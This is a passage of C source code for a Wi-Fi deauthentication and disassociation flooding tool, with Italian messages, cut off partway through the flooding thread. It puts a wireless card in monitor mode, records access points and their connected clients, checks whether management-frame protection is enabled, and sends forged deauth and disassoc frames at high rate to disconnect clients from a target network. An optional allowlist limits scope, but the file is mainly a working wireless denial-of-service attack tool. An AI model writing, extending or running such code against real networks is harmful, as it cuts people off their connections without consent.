#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <sys/socket.h>
#include <linux/if_packet.h>
#include <net/ethernet.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <linux/if.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <signal.h>
#include <sys/resource.h>
#include <sys/mman.h>
#include <errno.h>
#include <linux/if_ether.h>
#include <dirent.h>
#include <ctype.h>
#include <sys/wait.h>
#include <stdatomic.h>
#include <regex.h>

// ======================== CONFIG ========================
#define MAX_THREADS           32
#define MAX_CHANNELS          128
#define MAX_DISCOVERED_BSSID  200
#define MAX_CLIENTS_PER_BSSID 32
#define MAX_ALLOWLIST         256
#define SNDBUF_SIZE           (16 * 1024 * 1024)
#define RADIOTAP_LEN          18

// Deauth/disassoc direction: which addressing to stamp into a mgmt frame.
typedef enum {
    DIR_AP_TO_CLIENT = 0,  // addr1=client, addr2=bssid,   addr3=bssid
    DIR_CLIENT_TO_AP = 1   // addr1=bssid,  addr2=client,  addr3=bssid
} frame_dir_t;

#define DEAUTH_REASON_CODE 7  // "Class 3 frame received from nonassociated STA"

typedef enum {
    FRAME_CTS      = 0,
    FRAME_RTS      = 1,
    FRAME_DEAUTH   = 2,
    FRAME_DISASSOC = 3,
    FRAME_BEACON   = 4,
    FRAME_PROBE    = 5,
    FRAME_COUNT
} frame_type_t;

// frame_names used by frame_type_t enum, keep for gdb/symbols
static const char *frame_names[] __attribute__((unused)) = {
    "CTS", "RTS", "DEAUTH", "DISASSOC", "BEACON", "PROBE"
};

// ======================== RADIOTAP ========================
// Present bitmap 0x0000482e selects (low byte 0x2e): Flags(b1), Rate(b2),
// Channel(b3), dBm TX power(b5); (high byte 0x48): FHSS(b11) and TX flags(b14).
// The RATE field forces management frames out at the lowest basic rate
// (1 Mbps = 2 in 500 kbps units): the most robust, widely-decodable rate, which
// maximises reliability/pps for deauth/disassoc injection.
#define RADIOTAP_RATE_OFFSET    9       // byte index of the Rate field in the header
#define RADIOTAP_RATE_1MBPS     0x02    // 1 Mbps expressed in 500 kbps units
#define RADIOTAP_TXPOWER_OFFSET 16      // byte index of the dBm TX power field

static unsigned char radiotap_base[] = {
    0x00, 0x00,                    // revision, pad
    0x12, 0x00,                    // length = 18
    0x2e, 0x48, 0x00, 0x00,       // present: flags, rate, channel, fhss, txpower, txflags
    0x00,                          // flags
    RADIOTAP_RATE_1MBPS,           // rate: 1 Mbps (lowest basic rate)
    0x6c, 0x09, 0xa0, 0x00,       // channel: 2412MHz, 2GHz
    0x00, 0x00,                    // fhss
    0x10,                          // txpower (varies by chipset)
    0x08, 0x00                     // TX flags: No-ACK
};

static unsigned char radiotap_buf[RADIOTAP_LEN];
static int radiotap_txpower = 12; // default dBm

// ======================== FRAME TEMPLATES ========================
typedef struct {
    unsigned char data[512];
    int           len;
} frame_template_t;

static frame_template_t frame_templates[FRAME_COUNT];

static void build_frames(void) {
    unsigned char *p;

    // --- CTS ---
    memset(&frame_templates[FRAME_CTS], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_CTS].data + RADIOTAP_LEN;
    p[0] = 0xc4; p[1] = 0x00;
    p[2] = 0xff; p[3] = 0x7f;
    memset(p + 4, 0xff, 6);
    frame_templates[FRAME_CTS].len = RADIOTAP_LEN + 10;

    // --- RTS ---
    memset(&frame_templates[FRAME_RTS], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_RTS].data + RADIOTAP_LEN;
    p[0] = 0xb4; p[1] = 0x00;
    p[2] = 0xff; p[3] = 0x7f;
    memset(p + 4, 0xff, 6);
    memset(p + 10, 0xff, 6);
    frame_templates[FRAME_RTS].len = RADIOTAP_LEN + 16;

    // --- Deauth ---
    memset(&frame_templates[FRAME_DEAUTH], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_DEAUTH].data + RADIOTAP_LEN;
    p[0] = 0xc0; p[1] = 0x00;
    p[2] = 0x3a; p[3] = 0x01;
    memset(p + 4, 0xff, 6);
    memset(p + 10, 0xff, 6);
    memset(p + 16, 0xff, 6);
    p[22] = 0x00; p[23] = 0x00;
    p[24] = 0x07; p[25] = 0x00;
    frame_templates[FRAME_DEAUTH].len = RADIOTAP_LEN + 26;

    // --- Disassoc ---
    memset(&frame_templates[FRAME_DISASSOC], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_DISASSOC].data + RADIOTAP_LEN;
    p[0] = 0xa0; p[1] = 0x00;
    p[2] = 0x3a; p[3] = 0x01;
    memset(p + 4, 0xff, 6);
    memset(p + 10, 0xff, 6);
    memset(p + 16, 0xff, 6);
    p[22] = 0x00; p[23] = 0x00;
    p[24] = 0x06; p[25] = 0x00;
    frame_templates[FRAME_DISASSOC].len = RADIOTAP_LEN + 26;

    // --- Beacon (minimal template, extended per-packet) ---
    memset(&frame_templates[FRAME_BEACON], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_BEACON].data + RADIOTAP_LEN;
    p[0] = 0x80; p[1] = 0x00;
    p[2] = 0x00; p[3] = 0x00;
    memset(p + 4, 0xff, 6);
    memset(p + 10, 0xff, 6);
    memset(p + 16, 0x00, 6);
    p[22] = 0x00; p[23] = 0x00;
    p[32] = 0x64; p[33] = 0x00;
    p[34] = 0x04; p[35] = 0x00;
    frame_templates[FRAME_BEACON].len = RADIOTAP_LEN + 36;

    // --- Probe Resp (placeholder, same as beacon base) ---
    memset(&frame_templates[FRAME_PROBE], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_PROBE].data + RADIOTAP_LEN;
    p[0] = 0x50; p[1] = 0x00;
    p[2] = 0x00; p[3] = 0x00;
    memset(p + 4, 0xff, 6);
    memset(p + 10, 0xff, 6);
    memset(p + 16, 0x00, 6);
    p[22] = 0x00; p[23] = 0x00;
    p[32] = 0x64; p[33] = 0x00;
    p[34] = 0x04; p[35] = 0x00;
    frame_templates[FRAME_PROBE].len = RADIOTAP_LEN + 36;
}

// ======================== STATO ========================
static volatile sig_atomic_t running = 1;
static int g_num_threads = 4;
static int g_hold_ms = 1000;
static int g_channels[MAX_CHANNELS];
static int g_num_channels = 0;
static volatile int g_current_chan = 1;
static volatile int g_hopping = 0;
static char g_ifname[IFNAMSIZ];
static int g_ifindex = 0;
static unsigned char g_target_bssid[6];
static volatile int g_targeted = 0;
static volatile int g_verify = 1;
static unsigned char g_discovered_bssids[MAX_DISCOVERED_BSSID][6];
static int g_num_discovered = 0;
static volatile int g_lock_channel = 0;   // stay on the target BSSID's channel
static int g_target_channel = 0;          // resolved channel of the target BSSID

// Per-BSSID recon intelligence, indexed parallel to g_discovered_bssids[].
// Written by the sniffer thread, read by the display: protect with a mutex so
// the variable-length client list is observed consistently.
typedef struct {
    unsigned char clients[MAX_CLIENTS_PER_BSSID][6];
    int           num_clients;
    int           pmf_capable;   // RSN MFPC bit (7) seen in a beacon/probe-resp
    int           pmf_required;  // RSN MFPR bit (6) seen in a beacon/probe-resp
    int           rsn_seen;      // an RSN IE was parsed at least once
    int           rssi_dbm;      // last antenna-signal (dBm) for this BSSID
    int           rssi_valid;
} bssid_intel_t;

static bssid_intel_t g_intel[MAX_DISCOVERED_BSSID];
static pthread_mutex_t g_intel_lock = PTHREAD_MUTEX_INITIALIZER;

// Optional BSSID allowlist (scoped-to-your-own-network safeguard).
static unsigned char g_allowlist[MAX_ALLOWLIST][6];
static int g_num_allowlist = 0;
static int g_allowlist_active = 0;

// Stats aggregates: written by worker/aggregator threads, read by display.
// Use C11 atomics for correct cross-thread visibility instead of volatile.
static _Atomic unsigned long long g_total_attempted = 0;
static _Atomic unsigned long long g_total_sent = 0;
static _Atomic unsigned long long g_total_errors = 0;
static _Atomic unsigned long long g_verified_on_air = 0;
static _Atomic unsigned long long g_verification_fails = 0;
static _Atomic unsigned long long g_peak_pps = 0;

static FILE *g_log = NULL;
static volatile sig_atomic_t g_sigint_count = 0;
static char g_driver_name[64] = "unknown";

// ======================== UTILITY ========================
static void die(const char *msg) {
    fprintf(stderr, "\x1b[31m[!] %s: %s\x1b[0m\n", msg, strerror(errno));
    exit(1);
}

static long long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

// Returns 1 on a fully-parsed MAC, 0 otherwise (caller decides what to do).
static int parse_mac(const char *s, unsigned char *out) {
    int n = sscanf(s, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
                   &out[0], &out[1], &out[2], &out[3], &out[4], &out[5]);
    return n == 6;
}

static void mac_str(const unsigned char *m, char *buf) {
    sprintf(buf, "%02x:%02x:%02x:%02x:%02x:%02x",
            m[0], m[1], m[2], m[3], m[4], m[5]);
}

static const unsigned char MAC_BROADCAST[6] = {0xff,0xff,0xff,0xff,0xff,0xff};

static int mac_equal(const unsigned char *a, const unsigned char *b) {
    return memcmp(a, b, 6) == 0;
}

static int mac_is_broadcast(const unsigned char *m) {
    return mac_equal(m, MAC_BROADCAST);
}

// Stamp the three 802.11 addresses of a deauth/disassoc management frame for a
// given AP<->client direction. `wlan` must point at the 802.11 header (after
// radiotap) and the frame must be at least 16 bytes long (3 addresses).
// Reason code is written too. Returns 0 on success, -1 on bad input.
//   DIR_AP_TO_CLIENT: addr1=client, addr2=bssid,  addr3=bssid  (AP kicks client)
//   DIR_CLIENT_TO_AP: addr1=bssid,  addr2=client, addr3=bssid  (client leaves AP)
static int stamp_mgmt_addrs(unsigned char *wlan, int wlan_len,
                            const unsigned char *bssid,
                            const unsigned char *client,
                            frame_dir_t dir, unsigned char reason) {
    if (!wlan || !bssid || !client) return -1;
    if (wlan_len < 16) return -1;  // need fc(2)+dur(2)+addr1(6)+addr2(6)... 22 ideal
    if (dir == DIR_AP_TO_CLIENT) {
        memcpy(wlan + 4,  client, 6);  // addr1 = destination
        memcpy(wlan + 10, bssid,  6);  // addr2 = source
    } else {
        memcpy(wlan + 4,  bssid,  6);  // addr1 = destination
        memcpy(wlan + 10, client, 6);  // addr2 = source
    }
    if (wlan_len >= 16) memcpy(wlan + 16, bssid, 6);  // addr3 = bssid
    if (wlan_len >= 26) wlan[24] = reason;             // reason code (lo byte)
    return 0;
}

// Parse the RSN (802.11i) information element's RSN Capabilities field to learn
// PMF status. `ie` points at the IE *contents* (after the 1-byte ID and 1-byte
// length), `ie_len` is that declared length, and must already be validated to
// not exceed the captured buffer. Writes 1/0 into *mfpc (capable) and *mfpr
// (required). Returns 0 if the capabilities field was present, -1 otherwise.
// Layout: version(2) | group cipher(4) | pairwise count(2) | pairwise(4*n) |
//         akm count(2) | akm(4*m) | RSN capabilities(2).
static int parse_rsn_capabilities(const unsigned char *ie, int ie_len,
                                  int *mfpc, int *mfpr) {
    int off = 0;
    if (mfpc) *mfpc = 0;
    if (mfpr) *mfpr = 0;
    if (!ie || ie_len < 2) return -1;
    off += 2;                                   // version
    if (off + 4 > ie_len) return -1;
    off += 4;                                   // group cipher suite
    if (off + 2 > ie_len) return -1;
    int pw = ie[off] | (ie[off + 1] << 8);      // pairwise cipher count
    off += 2;
    if (pw < 0 || pw > 255) return -1;          // sanity bound
    if (off + 4 * pw > ie_len) return -1;
    off += 4 * pw;
    if (off + 2 > ie_len) return -1;
    int akm = ie[off] | (ie[off + 1] << 8);     // AKM suite count
    off += 2;
    if (akm < 0 || akm > 255) return -1;
    if (off + 4 * akm > ie_len) return -1;
    off += 4 * akm;
    if (off + 2 > ie_len) return -1;            // RSN capabilities present?
    unsigned char cap_lo = ie[off];             // bits 0-7
    if (mfpr) *mfpr = (cap_lo >> 6) & 0x1;       // MFPR bit 6 = PMF required
    if (mfpc) *mfpc = (cap_lo >> 7) & 0x1;       // MFPC bit 7 = PMF capable
    return 0;
}

// Parse one allowlist line into `out`. Strips a leading '#' comment and
// surrounding whitespace. Returns 1 if a MAC was parsed, 0 for a
// blank/comment/invalid line (caller skips it). Pure: no I/O, testable.
static int parse_allowlist_line(const char *line, unsigned char *out) {
    char tmp[256];
    snprintf(tmp, sizeof(tmp), "%s", line);
    char *hash = strchr(tmp, '#');   // strip inline/whole-line comment
    if (hash) *hash = '\0';
    char *s = tmp;
    while (*s && isspace((unsigned char)*s)) s++;            // ltrim
    char *e = s + strlen(s);
    while (e > s && isspace((unsigned char)e[-1])) *--e = 0; // rtrim
    if (*s == '\0') return 0;
    return parse_mac(s, out) ? 1 : 0;
}

// Returns 1 if `mac` is allowed: either no allowlist is active, or `mac` is in
// the allowlist. Centralises the scoping safeguard for discovery + targeting.
static int allowlist_permits(const unsigned char *mac) {
    if (!g_allowlist_active) return 1;
    for (int i = 0; i < g_num_allowlist; i++)
        if (mac_equal(mac, g_allowlist[i])) return 1;
    return 0;
}

#ifndef OMEGA_TEST_BUILD
// Load an allowlist file (one MAC per line, '#' comments). Aborts on a missing
// file so a typo can't silently widen scope. Caps at MAX_ALLOWLIST entries.
static void load_allowlist(const char *path) {
    FILE *fp = fopen(path, "r");
    if (!fp) {
        fprintf(stderr, "\x1b[31m[!] allowlist '%s': %s\x1b[0m\n",
                path, strerror(errno));
        exit(1);
    }
    char line[256];
    g_num_allowlist = 0;
    while (fgets(line, sizeof(line), fp)) {
        if (g_num_allowlist >= MAX_ALLOWLIST) break;
        unsigned char mac[6];
        if (parse_allowlist_line(line, mac)) {
            memcpy(g_allowlist[g_num_allowlist++], mac, 6);
        }
    }
    fclose(fp);
    g_allowlist_active = 1;
    printf("\x1b[32m[+] Allowlist: %d BSSID consentiti (scope limitato)\x1b[0m\n",
           g_num_allowlist);
}
#endif

// Validate an interface name before it is ever interpolated into a shell
// command (set_monitor_mode/set_channel use system()). Anything outside the
// allowlist could inject arbitrary commands, so we abort hard on a bad name.
static void validate_ifname(const char *name) {
    regex_t re;
    if (regcomp(&re, "^[A-Za-z0-9_-]{1,15}$", REG_EXTENDED) != 0) {
        fprintf(stderr, "\x1b[31m[!] regex interna fallita\x1b[0m\n");
        exit(1);
    }
    int bad = regexec(&re, name, 0, NULL, 0);
    regfree(&re);
    if (bad) {
        fprintf(stderr,
                "\x1b[31m[!] Nome interfaccia non valido: '%s' "
                "(ammessi solo [A-Za-z0-9_-], 1-15 char)\x1b[0m\n", name);
        exit(1);
    }
}

static float get_cpu_temp(void) {
    FILE *fp = fopen("/sys/class/thermal/thermal_zone0/temp", "r");
    if (!fp) return 0.0f;
    int t = 0;
    if (fscanf(fp, "%d", &t) != 1) t = 0;
    fclose(fp);
    return t / 1000.0f;
}

// ======================== CHIPSET DETECTION ========================
static const char *detect_driver(const char *ifname) {
    static char driver[64];
    char path[256];
    snprintf(path, sizeof(path), "/sys/class/net/%s/device/uevent", ifname);
    FILE *fp = fopen(path, "r");
    if (!fp) {
        snprintf(driver, sizeof(driver), "unknown");
        return driver;
    }
    char line[128];
    driver[0] = 0;
    while (fgets(line, sizeof(line), fp)) {
        if (strncmp(line, "DRIVER=", 7) == 0) {
            // Precision bounds the copy so the result always fits driver[].
            snprintf(driver, sizeof(driver), "%.*s", (int)sizeof(driver) - 1, line + 7);
            driver[strcspn(driver, "\n")] = 0;
            break;
        }
    }
    fclose(fp);
    if (!driver[0]) snprintf(driver, sizeof(driver), "unknown");
    return driver;
}

static void init_radiotap(const char *driver) {
    memcpy(radiotap_buf, radiotap_base, RADIOTAP_LEN);

    char low[64];
    strncpy(low, driver, sizeof(low) - 1);
    low[sizeof(low) - 1] = 0;
    for (int i = 0; low[i]; i++) low[i] = tolower((unsigned char)low[i]);

    if (strstr(low, "ar9271") || strstr(low, "ath9k") || strstr(low, "ath9k_htc")) {
        radiotap_txpower = 20;
        printf("\x1b[32m[+] Chipset: %s — radiotap AR9271 (20dBm, No-ACK)\x1b[0m\n", driver);
    } else if (strstr(low, "rt5572") || strstr(low, "rt2800") || strstr(low, "ralink")) {
        radiotap_txpower = 16;
        printf("\x1b[32m[+] Chipset: %s — radiotap Ralink (16dBm, No-ACK)\x1b[0m\n", driver);
    } else if (strstr(low, "mt76") || strstr(low, "mediatek") || strstr(low, "mt7921")) {
        radiotap_txpower = 16;
        printf("\x1b[33m[+] Chipset: %s — radiotap Mediatek-compat (16dBm, No-ACK)\x1b[0m\n", driver);
    } else {
        radiotap_txpower = 12;
        printf("\x1b[33m[+] Chipset: %s — radiotap generico (12dBm, No-ACK)\x1b[0m\n", driver);
    }

    radiotap_buf[RADIOTAP_TXPOWER_OFFSET] = (unsigned char)radiotap_txpower;
    // Force the lowest basic rate for reliable management-frame injection.
    radiotap_buf[RADIOTAP_RATE_OFFSET] = RADIOTAP_RATE_1MBPS;
}

// ======================== INTERFACCIA ========================
static int iface_exists(const char *name) {
    struct ifreq ifr;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) return 0;
    snprintf(ifr.ifr_name, IFNAMSIZ, "%s", name);
    int res = ioctl(s, SIOCGIFFLAGS, &ifr);
    close(s);
    return (res >= 0);
}

static int safe_cmd(const char *fmt, ...) {
    char cmd[512];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(cmd, sizeof(cmd), fmt, ap);
    va_end(ap);
    return WEXITSTATUS(system(cmd));
}

static int set_monitor_mode(const char *ifname, int enable) {
    if (enable) {
        safe_cmd("ip link set %s down", ifname);
        usleep(100000);
        int ret = safe_cmd("iw dev %s set type monitor", ifname);
        safe_cmd("ip link set %s up", ifname);
        usleep(200000);
        return ret;
    }
    safe_cmd("ip link set %s down", ifname);
    safe_cmd("iw dev %s set type managed", ifname);
    safe_cmd("ip link set %s up", ifname);
    safe_cmd("systemctl start NetworkManager 2>/dev/null");
    return 0;
}

static void set_channel(const char *ifname, int chan) {
    safe_cmd("iw dev %s set channel %d", ifname, chan);
}

#ifndef OMEGA_TEST_BUILD
// ======================== BSSID DISCOVERY ========================
static int discover_bssids(void) {
    // Do NOT reset g_num_discovered: a target seeded by main() (and any intel
    // already learned passively) must survive discovery. New BSSIDs are deduped
    // against what's already there below.
    FILE *fp = popen("nmcli -f BSSID,CHAN dev wifi 2>/dev/null | tail -n +2", "r");
    if (!fp) return 0;

    char line[256];
    int temp_channels[MAX_CHANNELS];
    int temp_count = 0;

    while (fgets(line, sizeof(line), fp)) {
        char bssid[32];
        int chan;
        if (sscanf(line, "%31s %d", bssid, &chan) == 2) {
            unsigned char parsed[6];
            if (!parse_mac(bssid, parsed)) continue;
            // Allowlist scoping: ignore anything not in scope.
            if (!allowlist_permits(parsed)) continue;

            if (chan > 0 && temp_count < MAX_CHANNELS) {
                int dup = 0;
                for (int i = 0; i < temp_count; i++)
                    if (temp_channels[i] == chan) { dup = 1; break; }
                if (!dup) temp_channels[temp_count++] = chan;
            }
            if (g_targeted && chan > 0 && mac_equal(parsed, g_target_bssid))
                g_target_channel = chan;  // remember target's channel for lock
            // Dedup against anything already present (e.g. the seeded target or
            // BSSIDs learned passively) before appending a fresh slot.
            int already = 0;
            for (int i = 0; i < g_num_discovered; i++)
                if (mac_equal(g_discovered_bssids[i], parsed)) { already = 1; break; }
            if (!already && g_num_discovered < MAX_DISCOVERED_BSSID) {
                memcpy(g_discovered_bssids[g_num_discovered], parsed, 6);
                memset(&g_intel[g_num_discovered], 0, sizeof(g_intel[g_num_discovered]));
                g_num_discovered++;
            }
        }
    }
    pclose(fp);

    if (temp_count > 0) {
        int fb[] = {36, 40, 44, 48, 149, 153, 157, 161, 165};
        for (int i = 0; i < 9; i++) {
            int dup = 0;
            for (int j = 0; j < temp_count; j++)
                if (temp_channels[j] == fb[i]) { dup = 1; break; }
            if (!dup && temp_count < MAX_CHANNELS)
                temp_channels[temp_count++] = fb[i];
        }
        g_num_channels = temp_count;
        memcpy(g_channels, temp_channels, temp_count * sizeof(int));
    } else {
        int def[] = {1,6,11,1,6,11,1,6,11,1,6,11,36,40,44,48,149,153,157,161,165};
        g_num_channels = 21;
        memcpy(g_channels, def, sizeof(def));
    }
    return g_num_discovered;
}
#endif /* OMEGA_TEST_BUILD */

// ======================== RECON / INTELLIGENCE ========================
// These over-the-air parsers handle attacker-controlled bytes, so they are
// always compiled (also into the test build) and exercised by unit tests.
// Find (or create) the intel slot for a BSSID. Caller must hold g_intel_lock.
// Returns index into g_intel[] / g_discovered_bssids[], or -1 if full.
static int intel_index_for(const unsigned char *bssid) {
    for (int i = 0; i < g_num_discovered; i++)
        if (mac_equal(g_discovered_bssids[i], bssid)) return i;
    if (g_num_discovered >= MAX_DISCOVERED_BSSID) return -1;
    // Allowlist scoping also applies to passively-learned BSSIDs.
    if (!allowlist_permits(bssid)) return -1;
    int idx = g_num_discovered++;
    memcpy(g_discovered_bssids[idx], bssid, 6);
    memset(&g_intel[idx], 0, sizeof(g_intel[idx]));
    return idx;
}

// Record a client MAC for a BSSID (deduped, capped). Caller holds g_intel_lock.
static void intel_add_client(int idx, const unsigned char *client) {
    if (idx < 0 || idx >= MAX_DISCOVERED_BSSID) return;
    if (mac_is_broadcast(client)) return;
    bssid_intel_t *it = &g_intel[idx];
    for (int i = 0; i < it->num_clients; i++)
        if (mac_equal(it->clients[i], client)) return;
    if (it->num_clients >= MAX_CLIENTS_PER_BSSID) return;
    memcpy(it->clients[it->num_clients++], client, 6);
}

// Walk a radiotap header and return the antenna-signal (dBm) field if present.
// `cap` is the captured length of the whole frame. Returns 1 and writes *dbm on
// success, 0 otherwise. Fully bounds-checked: never reads past `cap`.
// Field order within radiotap follows the bit order of the present bitmap, with
// each field aligned to its natural size. We only need the fields up to and
// including bit5 (dBm antenna signal), so we walk: TSFT(b0,8,align8),
// Flags(b1,1), Rate(b2,1), Channel(b3,4,align2), FHSS(b4,2,align2),
// dBm signal(b5,1).
static int radiotap_signal_dbm(const unsigned char *buf, int cap, int *dbm) {
    if (cap < 8) return 0;
    int rt_len = buf[2] | (buf[3] << 8);
    if (rt_len < 8 || rt_len > cap) return 0;
    unsigned int present = (unsigned int)buf[4] | ((unsigned int)buf[5] << 8) |
                           ((unsigned int)buf[6] << 16) | ((unsigned int)buf[7] << 24);
    int off = 8;
    // Skip any extended present bitmaps (bit31 chains another 4 bytes).
    unsigned int p = present;
    while (p & 0x80000000u) {
        if (off + 4 > rt_len) return 0;
        p = (unsigned int)buf[off] | ((unsigned int)buf[off+1] << 8) |
            ((unsigned int)buf[off+2] << 16) | ((unsigned int)buf[off+3] << 24);
        off += 4;
    }
    // align() helper inline; advance `off` to a multiple of `a`.
    #define RT_ALIGN(a) do { while (off % (a)) { if (off >= rt_len) return 0; off++; } } while (0)
    if (present & (1u << 0)) { RT_ALIGN(8); off += 8; }   // TSFT
    if (off > rt_len) return 0;
    if (present & (1u << 1)) { off += 1; }                 // Flags
    if (off > rt_len) return 0;
    if (present & (1u << 2)) { off += 1; }                 // Rate
    if (off > rt_len) return 0;
    if (present & (1u << 3)) { RT_ALIGN(2); off += 4; }   // Channel (freq+flags)
    if (off > rt_len) return 0;
    if (present & (1u << 4)) { RT_ALIGN(2); off += 2; }   // FHSS
    if (off > rt_len) return 0;
    if (present & (1u << 5)) {                             // dBm antenna signal
        if (off + 1 > rt_len) return 0;
        if (dbm) *dbm = (signed char)buf[off];
        #undef RT_ALIGN
        return 1;
    }
    #undef RT_ALIGN
    return 0;
}

// Parse a beacon/probe-response body for the DS-Parameter-Set IE (id=3) and
// return the operating channel if present. `body` points at the fixed mgmt body
// start (after the 24B header: timestamp(8)+interval(2)+caps(2)=12B fixed, then
// IEs). `body_len` is the captured bytes available from there. Bounds-checked:
// never reads past `body_len`. Returns the channel (1..255) or 0 if not found.
static int parse_beacon_channel(const unsigned char *body, int body_len) {
    int off = 12;  // skip timestamp + beacon interval + capability info
    while (off + 2 <= body_len) {
        unsigned char id  = body[off];
        unsigned char len = body[off + 1];
        if (off + 2 + len > body_len) break;  // IE overruns capture: stop
        if (id == 3 && len >= 1)              // DS Parameter Set: 1-byte channel
            return body[off + 2];
        off += 2 + len;
    }
    return 0;
}

// Parse a beacon/probe-response body for the RSN IE and update PMF flags for the
// given intel slot. `body` points at the fixed mgmt body start (after the 24B
// header: timestamp(8)+interval(2)+caps(2) = 12B of fixed fields, then IEs).
// `body_len` is the captured bytes available from there. Bounds-checked.
// Caller holds g_intel_lock.
static void parse_beacon_rsn(int idx, const unsigned char *body, int body_len) {
    if (idx < 0) return;
    int off = 12;  // skip timestamp + beacon interval + capability info
    while (off + 2 <= body_len) {
        unsigned char id  = body[off];
        unsigned char len = body[off + 1];
        if (off + 2 + len > body_len) break;  // IE overruns capture: stop
        if (id == 48) {  // RSN IE (802.11i)
            int mfpc = 0, mfpr = 0;
            if (parse_rsn_capabilities(body + off + 2, len, &mfpc, &mfpr) == 0) {
                g_intel[idx].pmf_capable  = mfpc;
                g_intel[idx].pmf_required = mfpr;
            }
            g_intel[idx].rsn_seen = 1;
        }
        off += 2 + len;
    }
}

#ifndef OMEGA_TEST_BUILD
// ======================== APPLY TARGET ========================
static void apply_target(unsigned char *buf, int len, const unsigned char *mac) {
    if (len < RADIOTAP_LEN + 4) return;
    unsigned char *wlan = buf + RADIOTAP_LEN;
    unsigned char fc = wlan[0];

    // Update channel frequency in radiotap
    int freq = 2412;
    if (g_current_chan >= 1 && g_current_chan <= 14) {
        freq = (g_current_chan == 14) ? 2484 : 2407 + (g_current_chan * 5);
        buf[12] = 0x20; buf[13] = 0x04;
    } else if (g_current_chan >= 32 && g_current_chan <= 177) {
        freq = 5000 + (g_current_chan * 5);
        buf[12] = 0x40; buf[13] = 0x01;
    }
    buf[10] = freq & 0xFF;
    buf[11] = (freq >> 8) & 0xFF;

    if (!mac) return;

    if (fc == 0xc0 || fc == 0xa0) {
        memcpy(wlan + 10, mac, 6);
        memcpy(wlan + 16, mac, 6);
    } else if (fc == 0xc4) {
        memcpy(wlan + 4, mac, 6);
    } else if (fc == 0xb4) {
        memcpy(wlan + 4, mac, 6);
        memcpy(wlan + 10, mac, 6);
    } else if (fc == 0x80) {
        memcpy(wlan + 16, mac, 6);
    }
}

// ======================== THREAD FLOODER ========================
typedef struct {
    int tid;
    // Written by the worker thread, read by the aggregator in main: atomic.
    _Atomic unsigned long long local_attempted;
    _Atomic unsigned long long local_sent;
    _Atomic unsigned long long local_errors;
} thread_ctx_t;

// Send one mgmt frame (deauth/disassoc) for a (bssid,client) pair in one
// direction. `tmpl` is FRAME_DEAUTH or FRAME_DISASSOC. Updates the ctx counters.
static void send_one_mgmt(int sock, thread_ctx_t *ctx, frame_type_t tmpl,
                          const unsigned char *bssid, const unsigned char *client,
                          frame_dir_t dir) {
    unsigned char buf[512];
    int pklen = frame_templates[tmpl].len;
    memcpy(buf, radiotap_buf, RADIOTAP_LEN);
    memcpy(buf + RADIOTAP_LEN, frame_templates[tmpl].data + RADIOTAP_LEN,
           pklen - RADIOTAP_LEN);
    apply_target(buf, pklen, NULL);  // stamp radiotap channel/freq only
    stamp_mgmt_addrs(buf + RADIOTAP_LEN, pklen - RADIOTAP_LEN,
                     bssid, client, dir, DEAUTH_REASON_CODE);
    if (pklen & 1) buf[pklen++] = 0x00;
    ctx->local_attempted++;
    if (send(sock, buf, pklen, 0) > 0) ctx->local_sent++;
    else ctx->local_errors++;
}

// Full effectiveness pass against a single target BSSID: broadcast deauth +
// disassoc (both directions to ff:ff:ff:ff:ff:ff), plus, for every known
// client, a unicast deauth + disassoc in both AP->client and client->AP
// directions. This is targeted (one AP) — not an indiscriminate flood.
static void blast_target(int sock, thread_ctx_t *ctx, const unsigned char *bssid) {
    static const frame_type_t mgmt[2] = { FRAME_DEAUTH, FRAME_DISASSOC };
    static const frame_dir_t  dirs[2] = { DIR_AP_TO_CLIENT, DIR_CLIENT_TO_AP };

    // Snapshot the client list under the lock so the sniffer can mutate freely.
    unsigned char clients[MAX_CLIENTS_PER_BSSID][6];
    int nclients = 0;
    pthread_mutex_lock(&g_intel_lock);
    for (int i = 0; i < g_num_discovered && nclients < MAX_CLIENTS_PER_BSSID; i++) {
        if (mac_equal(g_discovered_bssids[i], bssid)) {
            int nc = g_intel[i].num_clients;
            if (nc > MAX_CLIENTS_PER_BSSID) nc = MAX_CLIENTS_PER_BSSID;
            for (int c = 0; c < nc && nclients < MAX_CLIENTS_PER_BSSID; c++)
                memcpy(clients[nclients++], g_intel[i].clients[c], 6);
            break;
        }
    }
    pthread_mutex_unlock(&g_intel_lock);

    for (int m = 0; m < 2; m++) {
        // Broadcast: AP -> all (addr1=broadcast). Only AP->client makes sense.
        send_one_mgmt(sock, ctx, mgmt[m], bssid, MAC_BROADCAST, DIR_AP_TO_CLIENT);
        // Per-client unicast, both directions.
        for (int c = 0; c < nclients; c++)
            for (int d = 0; d < 2; d++)
                send_one_mgmt(sock, ctx, mgmt[m], bssid, clients[c], dirs[d]);
    }
}

static void *flood_thread(void *arg) {
    thread_ctx_t *ctx = (thread_ctx_t *)arg;
    unsigned int seed = time(NULL) ^ getpid() ^ (ctx->tid * 12345);

    int sock = socket(AF_PACKET, SOCK_RAW, 0);
    if (sock < 0) { ctx->local_errors++; return NULL; }

    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family = AF_PACKET;
    sll.sll_ifindex = g_ifindex;
    sll.sll_protocol = 0;
    if (bind(sock, (struct sockaddr *)&sll, sizeof(sll)) < 0) {
        close(sock); ctx->local_errors++; return NULL;
    }

    int one = 1;
    // Performance hints only: a failure here is non-fatal, just slower.
    if (setsockopt(sock, SOL_PACKET, PACKET_QDISC_BYPASS, &one, sizeof(one)) < 0)
        fprintf(stderr, "\x1b[33m[w] thread %d: PACKET_QDISC_BYPASS: %s\x1b[0m\n",
                ctx->tid, strerror(errno));
    int sndbuf = SNDBUF_SIZE;
    if (setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf)) < 0)
